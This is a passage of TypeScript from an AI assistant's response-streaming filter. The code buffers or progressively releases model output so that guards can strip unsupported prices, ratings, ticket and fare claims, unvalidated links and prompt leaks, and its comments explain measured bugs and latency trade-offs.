  const snippetPricesByEntity = new Map<string, number[]>()
  const snippetPlaceNames: string[] = []
  /** Retrieved prose that named exactly one place, keyed by that place. */
  const placeEntityTexts = new Map<string, string[]>()
  /** Places with a DIRECT ordering page — the only ones prose may call orderable. */
  const orderablePlaces = new Set<string>()
  /**
   * Venues with a DIRECT, entity-level ticket page — the only ones prose may
   * say sell tickets. A chain homepage (`https://cinestar.com.vn/`) is a front
   * door, not evidence about one cinema; `isDirectTicketUrl` draws that line.
   */
  const ticketablePlaces = new Set<string>()
  /** Validated commerce links the system handed the model this turn (CCP route / event / film projections). */
  const systemLinkUrls = new Set<string>()
  const systemLinks: Array<{ name: string; url: string }> = []
  const systemLinkLedger = createSystemLinkLedger()
  /** A flight result this turn carried `fare_status: 'not_verified'` (no approved fare source — booking hand-off only). */
  let flightFareUnverified = false
  /** A film result this turn had no showtime / ticket-price source (get_movie_showtimes returns them as null). */
  let movieFactsUnverified = false
  /**
   * Quality facts keyed by the venue they belong to.
   *
   * 🚨 THE FLAT ARRAYS CANNOT SAY WHOSE NUMBER IT IS. `placeRatings` is
   * batch-wide, so one rated row let the model state a rating for a DIFFERENT
   * restaurant. A rating, a review count and a phone number are each facts about
   * ONE business; they travel keyed by that business.
   */
  const ratingsByEntity = new Map<string, number[]>()
  const reviewCountsByEntity = new Map<string, number[]>()
  const phonesByEntity = new Map<string, string[]>()
  /** Today's opening hours per venue (G1b fallback sentence only; never a claim source). */
  const hoursByEntity = new Map<string, string>()
  /** c40 E8: the provider's published WEEK per venue — the only evidence a weekday closure claim may trace to. */
  const weekByEntity = new Map<string, Record<string, string>>()
  /** Consultative V1: the row's own address per venue, so a bare "Địa chỉ: …" line reads as a card listing. */
  const addressesByEntity = new Map<string, string>()
  /** G2: the provider's own price band per venue (`price_range_text` / `price_range`) — entity-level price evidence. */
  const priceBandsByEntity = new Map<string, PriceBand>()
  /** Rows the constraint filter kept with NO band under a stated budget (`_tappy_price_unconfirmed`). */
  const unpricedRowNames = new Set<string>()
  /**
   * Rating / distance evidence for `guardPlaceClaimsInText`, gathered the same
   * way and at the same moment as `snippetPrices`: read off the provider's own
   * rows as they stream past, never re-derived later. Empty means the provider
   * returned none, which is exactly when a stated rating or distance is
   * unsupported.
   */
  const placeRatings: number[] = []
  const placeDistancesKm: number[] = []
  const placeTexts: string[] = []
  /** Titles of a trusted now-showing listing retrieved this turn (searchIntel/filmSearch). */
  const filmTitlesSeen: string[] = []
  /** True once a search_places (food/spa/places) tool result was seen this turn. */
  let hadPlaceSearch = false
  /** Consultative V1: any tool call at all this turn (a `9:` frame). */
  let anyToolCalled = false
  // Travel-intent turns ALWAYS buffer, so the fail-closed guard can inspect and
  // redact a fabricated fare BEFORE any byte reaches the client — even when the
  // model answered from memory with no tool call at all.
  if (travelIntent) bufferMode = true
  // Same reasoning, same shape, for food/spa: a place turn that runs no tool would otherwise
  // stream straight through, and a price already sent cannot be redacted. A turn that DOES search
  // already buffers (a PLACE_TOOLS `9:` frame sets it below), so this only adds buffering to the
  // no-retrieval turns — short conversational replies, where the cost is small and the exposure
  // is highest.
  if (placeIntent) bufferMode = true
  // F-043: RISK_BACKSTOP=buffer holds a second-hand purchase reply so threshold parentheticals can
  // be removed and the risk block placed before the markers (live mode can only append + hedge).
  if (riskBackstopMode() === 'buffer' && isSecondHandPurchaseAdvice(collector?.userTexts ?? [userText])) bufferMode = true
  // Consultative V1: a decision turn buffers whether or not a tool runs, so the
  // search-claim guard can judge "mình đã kiểm tra" on a no-tool follow-up.
  // 31/10 (latency, one brain): the V1 frame is set by a keyword reading of the question and its prose guards are off on one brain (ce65ace), but this
  // hold stayed - every one-brain answer reached the user in one block at the end (measured: T03 12 s, nothing shown while the model wrote 7.5 s). On one
  // brain the TOOLS decide the hold (price, travel, place, product, plan and option turns still buffer below); the live egress filter covers the rest.
  if (collector?.consultativeV1 && collector?.oneBrain !== true) bufferMode = true
  // TAPPY_AGENT (hardening C): every agent answer is held until the settle-path guards (evidence, price, place claims, leak check) have run on the
  // COMPLETE text — nothing reaches the user before it is checked (the guards cannot retract text already sent).
  if (collector?.agentMode) bufferMode = true
  // Phase 8 (TAPPY_AGENT=2): every text change a settle-path stage makes goes to the run trace — observation only, never alters the text.
  // LEGACY_STREAM_TRACE (default OFF): counts-only per-stage records on the default path. Created only with the flag on and no agent run trace.
  // CONSULT_ONE_BRAIN (P0-2): the per-stage counters (sizes only, never text) are always on there, so a stage that cuts or would cut is visible without a flag.
  const legacyTrace = !collector?.guardTrace && (legacyStreamTraceEnabled() || collector?.oneBrain === true) ? createLegacyStreamTrace(undefined, { always: collector?.oneBrain === true }) : null
  const gt = (stage: string, before: string, after: string): void => {
    if (collector?.guardTrace && before !== after) { try { collector.guardTrace(stage, before, after) } catch { /* trace only */ } }
    else if (legacyTrace && before !== after) legacyTrace.stage(stage, before, after)
  }
  // TAPPY_ANSWER_V4 (owner 19/10): a QUALITY stage — one that deletes or rewrites a sentence because its claim is not in this turn's evidence — runs
  // in shadow: what it would have changed is logged (and traced as `shadow:<stage>`), the text it was given goes on unchanged. Off the flag: its
  // output is used, as before. Security / egress / leak / card / marker stages never go through this.
  // CONSULT_ONE_BRAIN (localhost 29/10, 25-question run): the same holds for the one-brain model. These stages matched the model's wording against the
  // rows by name and by number format, and a wording difference ("Mi" / "Smart", "–" / "-", "22:00, đánh giá") deleted a name, a table row or a
  // whole bullet whose figures the tools had returned. What they would have changed is logged and traced as before; the text goes on unchanged.
  const v4Shadow = (collector?.answerV4 === true && collector.consultV3 === true) || collector?.oneBrain === true
  const qual =(stage: string, before: string, after: string): string => {
    if (!v4Shadow || before === after) return after
    try { console.log(JSON.stringify({ type: 'tappyai_guard_shadow', stage, before_len: before.length, after_len: after.length })) } catch { /* log only */ }
    gt(`shadow:${stage}`, before, after)
    return before
  }
  // Local UAT only, opt-in (TAPPY_UAT_STREAM_TRACE=1, never in production): the VERBATIM model chunks that arrive and the frames that leave.
  const uatTrace = (ev: string, text: string): void => {
    // Audit-only structured trace (auditTrace.ts): delta = model text arriving, final = the frame that leaves the server.
    auditTrace(ev, ev === 'chunk_in' ? 'delta' : 'final', { text })
    if (process.env.TAPPY_UAT_STREAM_TRACE === '1' && process.env.NODE_ENV !== 'production') {
      try { console.log(JSON.stringify({ type: 'tappyai_uat_stream_trace', ev, text })) } catch { /* diagnostics only */ }
    }
  }
  /**
   * 🚨 A TICKET QUESTION MUST BE GUARDED EVEN WHEN NO PLACE TOOL RUNS.
   *
   * Measured 2026-09-09: "cuối tuần này ở Quận 1 có sự kiện gì hay, mua vé ở
   * đâu?" was answered with `get_news` + `web_search`. `needProfile.domain` was
   * not `places`, so `placeIntent` was false, `bufferMode` stayed false — and
   * `emitReconstructed` returns early on `!bufferMode`, so NOT ONE guard ran and
   * the bytes were already on the wire.
   *
   * 🔑 THE TRIGGER IS THE USER'S OWN WORDS, decided before generation, so it is
   * deterministic and costs nothing. Only turns that actually ask about vé /
   * suất chiếu are affected: weather, gold price, news and chitchat keep the
   * fully live path they have today.
   *
   * 🔑 STREAMING IS PRESERVED, NOT TRADED AWAY. Such a turn joins the
   * `progressive` path, and `safeFlushPoint` already holds exactly the sentences
   * the ticket rules can remove — so the claim-free part still streams as it
   * arrives.
   */
  const ticketIntent = mentionsTickets(userText)
  if (ticketIntent) bufferMode = true
  /**
   * The same shape for a COMMERCE HANDOFF turn (Final local live UAT, 14 Sep 2026): a user who
   * names a registry merchant or asks for events gets the platform's validated links, and the
   * prose hygiene that unmakes a mislabelled or front-door merchant link runs at settle time —
   * a live-streamed "[Ticketbox.vn](https://ticketbox.vn/)" was measured getting through.
   */
  // CONSULT_ONE_BRAIN (P0-3): a turn that names several merchants is a comparison and names none (requestedProviderOf `unambiguousOnly`).
  const requestedProviderId = requestedProviderOf(userText, { unambiguousOnly: collector?.oneBrain === true })
  const commerceHandoffIntent = !!requestedProviderId || entertainmentCapabilityOf(userText) === 'event_ticket'
  if (commerceHandoffIntent) bufferMode = true
  // 31/10 (latency): which start-of-turn reason holds a one-brain answer back (observation only; names, no text).
  if (collector?.oneBrain === true) console.log(JSON.stringify({ type: 'tappyai_buffer_reasons', hold: bufferMode, travel: travelIntent, place: placeIntent, v1: !!collector.consultativeV1, agent: !!collector.agentMode, ticket: ticketIntent, commerce: commerceHandoffIntent }))
  /**
   * A5-P1. Buffering the WHOLE places reply was broader than the danger: measured on production
   * 63313d5, shopping showed content at 2.2s and food at 15.4s with the same pipeline and the same
   * total — 13.5s of blank screen.
   *
   * So the reply still buffers and the guard still runs on all of it, but the part that is
   * PROVABLY not redactable is released as it arrives. `safeFlushPoint` only ever returns whole
   * sentences containing no money claim, and the guard only ever removes sentences that contain
   * one — so nothing released here could have been taken away later.
   *
   * Stops the moment a place tool appears: after that, `injectPlaceEnrichment` rewrites the text
   * to position photos, and text already sent cannot be repositioned.
   */
  // Consultative V1: its guards judge sentences that carry no money claim (a search claim, an
  // atmosphere adjective, a card re-listing), so "provably not redactable" no longer holds for
  // a money-free sentence — the V1 turn keeps the whole reply until the guards have run.
  const progressive = (placeIntent || ticketIntent) && !travelIntent && !collector?.consultativeV1
  /**
   * C2 P2 · SafeFlush for an AGENT answer (progressiveFlush.ts agentSafeFlushPoint), both flags default OFF:
   *   C2_SAFEFLUSH=1                      SHADOW — the point is computed and what WOULD have been released is checked against the settled text
   *                                       (`tappyai_safeflush_shadow`); nothing is released early.
   *   C2_SAFEFLUSH=1 + C2_AGENT_STREAM=1  LIVE — the provable paragraphs are released as they complete; at settle, a released prefix the settled
   *                                       text does not begin with is a violation: nothing more is sent (never a second copy), the turn is
   *                                       marked `interrupted` (tappy.turn_status.v1), and the violation is logged.
   *   C2_AGENT_STREAM=1 without C2_SAFEFLUSH → unsupported: ignored (fail closed, logged once).
   * Off for any turn whose guards rewrite prose wholesale (see agentFlushEligible).
   */
  const c2SafeFlush = (process.env.C2_SAFEFLUSH ?? '').trim() === '1'
  const c2AgentStream = (process.env.C2_AGENT_STREAM ?? '').trim() === '1'
  if (collector?.agentMode && c2AgentStream && !c2SafeFlush) console.log(JSON.stringify({ type: 'tappyai_safeflush', decision: 'unsupported_combo', detail: 'C2_AGENT_STREAM needs C2_SAFEFLUSH' }))
  const agentFlushMode: 'off' | 'shadow' | 'live' = !collector?.agentMode || !c2SafeFlush ? 'off' : c2AgentStream ? 'live' : 'shadow'
  const AGENT_FLUSH_TOOLS = new Set(['web_search', 'read_page', 'get_news', 'get_weather', 'get_gold_price'])
  let agentFlushStop: string | null = null
  let shadowReleased = ''
  // whether THIS branch (the agent SafeFlush) released text — the legacy progressive release of the same turn is not ours to settle
  let agentFlushReleased = false
  // C2 P2 · step-finish frames (`e:`) that arrive AFTER the agent SafeFlush released text are held and re-emitted after the settle remainder:
  // otherwise the remainder (sent at `d:`) lands after `e:`, and the downstream stepRepeatGuard treats it as a NEW step and drops its sentences
  // that look like the released ones — a silent loss (history ≠ what the reply should be). Only in LIVE mode, only once text was released.
  const agentHeldStepEnds: string[] = []
  const releaseHeldStepEnds = (controller: TransformStreamDefaultController): void => {
    for (const l of agentHeldStepEnds.splice(0)) controller.enqueue(new TextEncoder().encode(l + '\n'))
  }
  const riskHold = riskBackstopMode() === 'buffer' && isSecondHandPurchaseAdvice(collector?.userTexts ?? [userText])
  const agentFlushEligible = (): boolean => {
    if (agentFlushMode === 'off' || agentFlushStop) return false
    const why = placeToolSeen ? 'place_tool' : collector?.consultativeV1 ? 'consultative_v1' : collector?.planTurn ? 'plan_turn' : travelIntent ? 'travel' : ticketIntent ? 'ticket' : commerceHandoffIntent ? 'commerce_handoff' : riskHold ? 'risk_backstop' : gateTools.find(t => !AGENT_FLUSH_TOOLS.has(t)) ? 'tool_not_allowed' : null
    if (why) { agentFlushStop = why; console.log(JSON.stringify({ type: 'tappyai_safeflush', decision: 'off_for_turn', reason: why, mode: agentFlushMode })); return false }
    return true
  }
  /**
   * C2 P2 · the settle side of the agent SafeFlush, called once at the final send with the settled text and where the released prefix ends in it.
   *   SHADOW: would the provable prefix have survived settle? — measured and logged (`tappyai_safeflush_shadow`), nothing changes.
   *   LIVE:   a released prefix the settled text does not begin with is a VIOLATION → fail closed: returns true (the caller then sends nothing more —
   *           never a second copy, never a different version), the turn is marked `interrupted` (tappy.turn_status.v1), the violation logged; the
   *           stored reply is what the client received. Otherwise the stored reply is the released prefix + the rest the caller sends.
   * The legacy progressive path (non-agent) is untouched: it never reaches this (agentFlushMode is 'off' there).
   * Note: a released agent paragraph never ends in whitespace (agentHoldReason holds irregular whitespace), so the caller's alignment keeps the
   * paragraph break that follows it in what it sends.
   */
  const agentSettle = (outText: string, releasedEnd: number | null, controller: TransformStreamDefaultController): boolean => {
    if (agentFlushMode === 'shadow') {
      const aligned = shadowReleased ? alignReleasedPrefix(outText, shadowReleased) !== null : true
      console.log(JSON.stringify({ type: 'tappyai_safeflush_shadow', would_release_chars: shadowReleased.length, settled_chars: outText.length, survives: aligned, off_reason: agentFlushStop }))
      return false
    }
    if (agentFlushMode !== 'live' || !agentFlushReleased || !flushedSent) return false
    if (releasedEnd === null) {
      console.warn(JSON.stringify({ type: 'tappyai_safeflush_violation', released_chars: flushedSent.length, settled_chars: outText.length }))
      controller.enqueue(new TextEncoder().encode('8:' + JSON.stringify([{ kind: 'tappy.turn_status.v1', v: 1, status: 'interrupted', reason: 'safeflush_violation' }]) + '\n'))
      finalReplyText = flushedSent
      return true
    }
    finalReplyText = flushedSent + outText.slice(releasedEnd)
    return false
  }
  let placeToolSeen = false
  // A1(a)+(b): the row count of the place result just read (null = the result was not a place
  // search), and whether the turn's preliminary fold + "found" progress already went out.
  let lastPlaceRows: number | null = null
  let preliminarySent = false
  // POST-UAT B5: whether a preliminary CARD frame actually went out (the decision must retract it when it has no card).
  let preliminaryCardsSent = false
  /**
   * Defaults to `not_run` and only moves when a place tool result actually arrives, so a
   * recall turn or a non-place conversation is left exactly as it was before this existed.
   */
  let placeSearchStatus: PlaceSearchStatus = 'not_run'
  let flushedText = ''
  /**
   * What the client actually RECEIVED of the released prefix. `flushedText` is the raw model text;
   * the bytes sent are `unemphasizeLinks` of it, because the settled reply is unemphasized too
   * (`scaffoldStripped`) and the final "send the remainder" subtraction compares against the
   * settled text. Measured live (C3 run 20, 2026-09-20): a released "**[trang CGV](…)**" no longer
   * prefixed the settled "[trang CGV](…)", the belt failed, and the whole reply went out twice.
   */
  let flushedSent = ''
  /** True once the shopping decision has gone out early, so it is not sent twice. */
  let earlyShoppingMarkerSent = false
  // The exact text the early shopping send put on the wire (the stored reply must be what the client received).
  let earlyMarkerSentText = ''
  /**
   * A tool step has completed and the model has not spoken since — B12.
   *
   * A tool turn is two model steps: the model says what it is about to do ("I'll find some great
   * coffee shops in District 1 for you!"), the tool runs, then the model answers ("Here are my
   * top picks…"). Both steps emit ordinary `0:` text frames, and the frames were appended with
   * nothing between them, so the reply read:
   *
   *     …in District 1 for you!Here are my top picks for you:
   *
   * Observed identically on Web and Android because both consume this same stream — which is why
   * the separator belongs here, once, and not as a space bolted on in each client.
   *
   * Set when a tool call or result goes by; consumed by the next text frame, which is what makes
   * it a BOUNDARY marker rather than a "did a tool ever run" flag.
   */
  let awaitingPostToolText = false
  /**
   * Everything the assistant has said this turn, across BOTH paths.
   *
   * 🚨 Needed because the two halves of a place turn live in different variables. The preamble
   * arrives BEFORE the `9:` frame, so `bufferMode` is still false and it streams live into
   * `liveText`; the answer arrives after and accumulates in `mainText`. A first attempt at this
   * fix tested `mainText` alone, found it empty at the boundary, and inserted nothing — the
   * concatenation survived on exactly the turn it was written for.
   *
   * Only the tail is ever read, but keeping the whole string costs nothing and keeps the meaning
   * obvious.
   */
  let assistantSoFar = ''
  /** Candidate names this reply actually named — see TurnEvidence.presentedNames. */
  let presentedNames: string[] = []
  /** The cards above the fold in render order (see TurnEvidence.cardOrder). */
  let cardOrder: string[] = []
  /** R14: the reply text as sent (buffered turns) — the consult state records the stated pick from it. */
  let finalReplyText = ''
  /** Canonical ids of HELD candidates this reply named — see TurnEvidence.presentedIds. */
  let presentedIds: string[] = []
  /** Names the reply presents as options that no evidence backs — see below. */
  let ungroundedNames: string[] = []
  /**
   * The live-path text, recorded purely so presentation tracking does not
   * depend on bufferMode.
   *
   * Measured: a pure-reuse decision turn named Cosa Nostra and AnAn, but no
   * tool ran, so nothing buffered, so `presentedIds` stayed empty and the next
   * "quán đó" resolved against a reply two turns older.
   */
  let liveText = ''

  /**
   * P3-F2. Exactly what the live path has already put on the wire, so the next release can send
   * the difference. A STRING rather than a length because `releasableLiveText` can shorten what
   * it returns (an image becomes its alt).
   */
  let liveReleased = ''
  /**
   * The FILTERED text the last live release was cut from. Equal to `liveReleased` until a later egress decision removes bytes the
   * client already has (30/10 P0: since 1552a18 an unowned tail citation goes with the whitespace before it, and that space was
   * released while the `[` was still arriving). Those bytes cannot be taken back; the release resumes after them from where the
   * filtered text and this string still agree — only filtered text is ever sent, never `liveText`.
   */
  let liveFiltered = ''

  /**
   * Sends what `filtered` (an egress-filtered view of `liveText`) adds to what was released. When it no longer extends the last
   * filtered text, it resumes from their common prefix once that is settled: at the end of the stream, or when a line has ended after
   * the point where they part (the tail-citation rule judges a link by its own line only). Before 30/10 this case returned for the
   * rest of the turn — the answer stopped mid-way with no error (Q16: 1 753 characters written, 227 received).
   */
  const releaseFiltered = (controller: TransformStreamDefaultController, filtered: string, endOfStream: boolean) => {
    let base = liveFiltered
    if (!filtered.startsWith(base)) {
      let k = 0
      while (k < base.length && k < filtered.length && base[k] === filtered[k]) k++
      if (!endOfStream && filtered.indexOf('\n', k) === -1) return
      console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'live_prefix_resumed', dropped: base.length - k, formatting_only: /^[\s*_~]*$/.test(base.slice(k)) }))
      base = filtered.slice(0, k)
    }
    liveFiltered = filtered
    if (filtered.length === base.length) return
    const slice = filtered.slice(base.length)
    liveReleased += slice
    controller.enqueue(encoder.encode('0:' + JSON.stringify(slice) + '\n'))
  }

  /**
   * The one place live assistant text leaves this filter — the B12 step break and the model's
   * own deltas both go through here, so the guard cannot be bypassed by whichever of them a
   * future change touches. Releases only the prefix `releasableLiveText` vouches for, which for a
   * turn with no link/image token is all of it, in the same frame.
   */
  let liveLeak = false
  const emitLive = (controller: TransformStreamDefaultController, addition: string) => {
    liveText += addition
    assistantSoFar += addition
    // PHIÊN LUNA safety: stop releasing the moment the live text echoes the prompt / shows a secret shape.
    if (liveLeak) return
    if (collector?.leakCheck?.(liveText).leak) { liveLeak = true; console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'luna_leak', path: 'live' })); return }
    releaseFiltered(controller, releasableLiveText(liveText, false, allowedUrls), false)
  }

  /** End of stream: a still-forming token is no longer forming — release what it turned out to be, sanitised. */
  /**
   * Egress telemetry: how many URLs the guard withheld, and on which hosts — counts and hosts only,
   * never the text. Without it a turn whose links vanished cannot be told apart from a turn whose
   * model wrote none (live verification 2026-09-25).
   */
  let egressLogged = false
  const logEgress = (path: 'live' | 'settle', before: string, after: string) => {
    if (egressLogged) return
    const kept = new Set(extractUrls(after).map(normalizeUrl))
    const removed = extractUrls(before).filter(u => !kept.has(normalizeUrl(u)))
    if (removed.length === 0) return
    egressLogged = true
    const hostOf = (u: string) => { try { return new URL(u).host } catch { return '?' } }
    console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'egress', path, removed: removed.length, hosts: [...new Set(removed.map(hostOf))].slice(0, 8) }))
  }

  /**
   * The final markdown normaliser for the BUFFERED path, never at the cost of the released prefix:
   * when normalising would rewrite bytes the client already has (A5-P1 progressive release), the
   * text is kept as it was — re-sending the whole reply is worse — and the clients' render-time
   * bold balancing covers it.
   */
  const settleMarkdown = (text: string): string => {
    const normalized = normalizeReplyMarkdown(text)
    if (normalized === text) return text
    return !flushedSent || alignReleasedPrefix(normalized, flushedSent) !== null ? normalized : text
  }

  const flushLive = (controller: TransformStreamDefaultController) => {
    if (bufferMode) return
    if (liveLeak) {
      const tail = (liveReleased ? '\n\n' : '') + (/^en/i.test(String(lang)) ? LEAK_REPLACEMENT_EN : LEAK_REPLACEMENT_VI)
      controller.enqueue(encoder.encode('0:' + JSON.stringify(tail) + '\n'))
      liveReleased += tail
      return
    }
    const settled = releasableLiveText(liveText, true, allowedUrls)
    logEgress('live', liveText, settled)
    // Same final normaliser as the buffered path, but the live prefix is already on the client and
    // cannot be rewritten: it applies only when the released bytes are untouched by it. Otherwise
    // the text goes out as before and the clients' render-time balancing covers the prefix.
    const normalized = normalizeReplyMarkdown(settled)
    releaseFiltered(controller, normalized.startsWith(liveFiltered) ? normalized : settled, true)
  }

  /**
   * P3-F2/F4 on the A5-P1 progressive release (buffered, before any place tool): never cut a
   * link/image/URL token in half — stop the release where one is still forming — and release
   * each slice through the same live egress rule (no image is owned before a place tool).
   */
  const egressPoint = (point: number): number => {
    const from = formingStart(mainText.slice(0, point))
    return from === -1 ? point : Math.min(point, from)
  }
  const egressSlice = (slice: string): string => releasableLiveText(slice, true, allowedUrls)

  /**
   * F-043 — the risk-first backstop for second-hand purchase advice (`riskBackstop.ts`). One
   * function, two call sites: the buffered path applies it to the prose before the structured
   * blocks are appended; the live path (no tool, nothing buffered — exactly the T4 / G5 turns)
   * applies it to what was streamed and emits the appended text as one last `0:` frame before
   * `d:`. Fixed text only; the model's own prose is never removed except a parenthetical that
   * carries an unsourced numeric threshold. Behind RISK_BACKSTOP until the owner approves the
   * block text.
   */
  const riskBackstopOn = riskBackstopEnabled()
  let riskBackstopRan = false
  const riskBackstopped = (text: string, live = false): string => {
    if (!riskBackstopOn || riskBackstopRan) return text
    const r = applyRiskBackstop(text, collector?.userTexts ?? [userText], lang, { live })
    if (r.text !== text) {
      riskBackstopRan = true
      console.log(JSON.stringify({ type: 'tappyai_guard', guard: 'risk_backstop', appended: r.appended, pointer: r.pointerAppended, thresholds_removed: r.thresholdsRemoved, threshold_hedged: r.thresholdHedged }))
    }
    return r.text
  }

  /**
   * Which HELD candidates does this text actually name?
   *
   * Presentation is about what the USER READ. Being held, ranked, or considered
   * is explicitly not enough — only a name appearing in the finished reply.
   */
  const namedHeldIds = (text: string): string[] => {
    if (!text) return []
    const hay = normalizeVN(text.toLowerCase())
    // ORDER OF APPEARANCE, not pool order: "quán đó" refers to the primary
    // recommendation, which is the FIRST candidate the reply names. Returning
    // pool order made that resolution arbitrary.
    return (seed?.heldCandidates ?? [])
      .map(c => ({ id: c.candidateId, at: c.name.trim() ? hay.indexOf(normalizeVN(c.name.trim().toLowerCase())) : -1 }))
      .filter(x => x.at >= 0)
      .sort((a, b) => a.at - b.at)
      .map(x => x.id)
  }
  let emitted = false
  /** M5: Luna's ranking block was applied to the card data this turn (rankingContract.ts). */
  let lunaRanked = false
  /** M5: the cards shown under semantic ranking when there is no ranking line — the venues Luna named (null = not that case). */
  let namedOnlyCards: string[] | null = null
  /** M5: the cards above the fold under Luna's ranking — its ranked list, in its order. */
  const lunaFold = (): string[] => (collector?.placesRecommendations ?? []).slice(0, CARD_FOLD_SHOWN).map(r => r.entity.identity.name).filter((n): n is string => !!n)

  const PLACE_TOOLS = new Set(['search_places', 'get_hotel_prices', 'search_products'])

  /**
   * Structured shopping records seen this turn, for the spec guard.
   *
   * 🚨 READING ONLY `shopping_results` MADE THE GUARD INERT ON EVERY LIVE TURN.
   * `searchProducts` has two paths and they do not agree on a key: when Serper's
   * /shopping endpoint answers - the PRIMARY path, and the one production takes -
   * the structured rows land in `search_results` and there is no
   * `shopping_results` key at all. Only the organic fallback emits that name.
   *
   * So on a normal shopping turn this array stayed empty, the guard was skipped
   * for want of candidates, and a measured localhost reply asserted
   * "Máy này nhẹ, pin tốt" - a weight claim AND a battery claim, the two
   * attributes this guard exists to stop, neither of which Serper ever returns.
   *
   * The same wrong-key defect was already found and fixed for RANKING in
   * `route.ts` (see the comment on `keys` there); the collector was never
   * updated with it. Both arrays are read now, deduped by title, so whichever
   * path the provider took the guard sees real product names.
   */
  const specRecords: SpecEvidence[] = []
  const addSpecRecords = (rows: unknown) => {
    if (!Array.isArray(rows)) return
    for (const row of rows) {
      const r = row as { title?: string; weightKg?: number; batteryHours?: number }
      if (!r?.title || specRecords.some(e => e.name === r.title)) continue
      specRecords.push({ name: r.title, weightKg: r.weightKg, batteryHours: r.batteryHours })
    }
  }

  /**
   * Merge places by name, upgrading an entry that gains a photo later. Shared by
   * the `a:` handler and the seed so the two can never inject the same place
   * twice — CASE C in the tests.
   */
  const mergePlaces = (incoming: PlaceLike[]) => {
    for (const p of incoming) {
      const key = (p.name || '').trim().toLowerCase()
      if (!key) continue
      const existing = latestPlaces.find(q => (q.name || '').trim().toLowerCase() === key)
      if (!existing) { latestPlaces.push(p); continue }
      const savedPlaceId = existing.place_id
      const savedWebsiteUri = existing.website_uri
      if (!hasPhoto(existing) && hasPhoto(p)) Object.assign(existing, p)
      // Identity flows independently of photo — a later frame may carry
      // place_id / website_uri for a name we already saw. Preserve any valid
      // existing identity value; otherwise fill from incoming.
      if (!existing.place_id && savedPlaceId) existing.place_id = savedPlaceId
      if (!existing.website_uri && savedWebsiteUri) existing.website_uri = savedWebsiteUri
      if (!existing.place_id && typeof p.place_id === 'string') existing.place_id = p.place_id
      if (!existing.website_uri && typeof p.website_uri === 'string') existing.website_uri = p.website_uri
    }
  }

  // Seed BEFORE the stream is read, so the very first frame already sees the
  // same world the `9:`/`a:` path would have built. Presence of any evidence is
  // what `bufferMode` really means ("a place tool produced something this
  // turn"), so it is set from the same condition the `9:` frame uses.
  if (seed) {
    mergePlaces(Array.isArray(seed.places) ? seed.places : [])
    for (const r of Array.isArray(seed.productRecords) ? seed.productRecords : []) {
      const key = r?.link || r?.title
      if (key && !productRecords.some(e => (e.link || e.title) === key)) productRecords.push(r)
    }
    for (const q of Array.isArray(seed.productQueries) ? seed.productQueries : []) {
      if (q && !productQueries.includes(q)) productQueries.push(q)
    }
    if (latestPlaces.length > 0 || productRecords.length > 0 || productQueries.length > 0) {
      bufferMode = true
    }
  }

  // Collector first (it holds the real enrichment post-B4), then anything found
  // in the stream for a name the collector didn't cover — so a slim frame and a
  // legacy fat frame both work, and neither can shadow the other's photo.
  const resolvePlaces = (): PlaceLike[] => {
    if (!collector || collector.places.length === 0) return latestPlaces
    const merged: PlaceLike[] = [...collector.places]
    const seen = new Set(merged.map(p => (p.name || '').trim().toLowerCase()))
    for (const p of latestPlaces) {
      const key = (p.name || '').trim().toLowerCase()
      if (!key) continue
      const existing = merged.find(q => (q.name || '').trim().toLowerCase() === key)
      if (!existing) { merged.push(p); seen.add(key); continue }
      const savedPlaceId = existing.place_id
      const savedWebsiteUri = existing.website_uri
      if (!hasPhoto(existing) && hasPhoto(p)) Object.assign(existing, p)
      // Identity flows independently of photo — the collector holds enrichment
      // (photos / order links) while latestPlaces from the `a:` frame carries
      // the Google Places identity. Both must land on the same object so the
      // late photo resolver (resolvePlacePhotos) can use place_id / website_uri.
      if (!existing.place_id && savedPlaceId) existing.place_id = savedPlaceId
      if (!existing.website_uri && savedWebsiteUri) existing.website_uri = savedWebsiteUri
      if (!existing.place_id && typeof p.place_id === 'string') existing.place_id = p.place_id
      if (!existing.website_uri && typeof p.website_uri === 'string') existing.website_uri = p.website_uri
    }
    return merged
  }

  const emitReconstructed = async (controller: TransformStreamDefaultController) => {
    if (emitted) return
    emitted = true
    if (!bufferMode) return // nothing buffered — everything already streamed live
    // CONSULT_ONE_BRAIN (P0-3): the tools the model called decide which turn this is; the keyword reading of the question is only the fallback. A travel tool makes it a travel
    // turn even with no travel word; a shopping tool without a travel tool makes it a shopping turn ("tư vấn … dễ vệ sinh. Shopee hay … mua chỗ nào" matches the route pattern "tư … vệ").
    if (collector?.oneBrain === true) {
      const travelTool = gateTools.some(n => TRAVEL_TOOLS.has(n))
      travelIntent = travelTool || (travelIntent && !gateTools.includes('search_products'))
    }
    // CONSULT_ONE_BRAIN: the plan the model handed to present_plan becomes the [TAPPY_PLAN] block (the brochure card and its share page),
    // here, before the photo, link-egress, price and trip-fact guards below read the text. The model writes only the short summary around it.
    if (collector?.oneBrain && collector.planBlock && !mainText.includes('[TAPPY_PLAN]')) mainText = `${mainText.trimEnd()}\n\n[TAPPY_PLAN]${collector.planBlock}[/TAPPY_PLAN]`
    /**
     * Phase 8 M5 (TAPPY_AGENT=2) — LUNA'S RANKING. The machine line Luna ends a recommendation with ([TAPPY_RANK]…) is removed from the
     * reply here, before any guard reads it, and applied to the card data: only the candidates Luna ranked, in its order, its first pick
     * recommended with its own (qualitative) reason; `none` → no card. Everything downstream (photos, fold, emphasis) then reads that.
     * No block / no matching name → the pre-M5 behaviour (cards follow the venues the reply names). See rankingContract.ts.
     */
    // CONSULT_ONE_BRAIN: no ranking line is asked of the model; the cards follow the items its answer names (proseRanking.ts, below).
    if (collector?.semanticRanking || collector?.oneBrain === true) {
      const ex = collector.semanticRanking ? extractRanking(mainText) : { text: mainText, contract: null as RankingContract | null, malformed: false }
      mainText = ex.text
      const rt: Record<string, unknown> = { block: ex.contract ? 'ok' : ex.malformed ? 'malformed' : 'absent', via: ex.contract ? 'inline' : null }
      // WS2: no valid inline block, and the turn has candidates → the decision is RECORDED from the final answer (one structured Luna
      // call, validated by code — decisionRecord.ts). The answer is the decision; this is its machine-readable form.
      let contract = ex.contract
      // CONSULTATIVE_IN_AGENT (collector.planTurn, only set under the flag on a trip-plan turn): the plan is the whole answer. The venues in it
      // are the itinerary, not a recommendation — ranking them (inline line or the recorder, which reads the reply WITH the plan) turned a plan
      // into "plan + three Luna-ranked venue cards" and cost one extra model call (UAT 10/10, Đà Lạt 3 ngày, ranking via=structured cards=3).
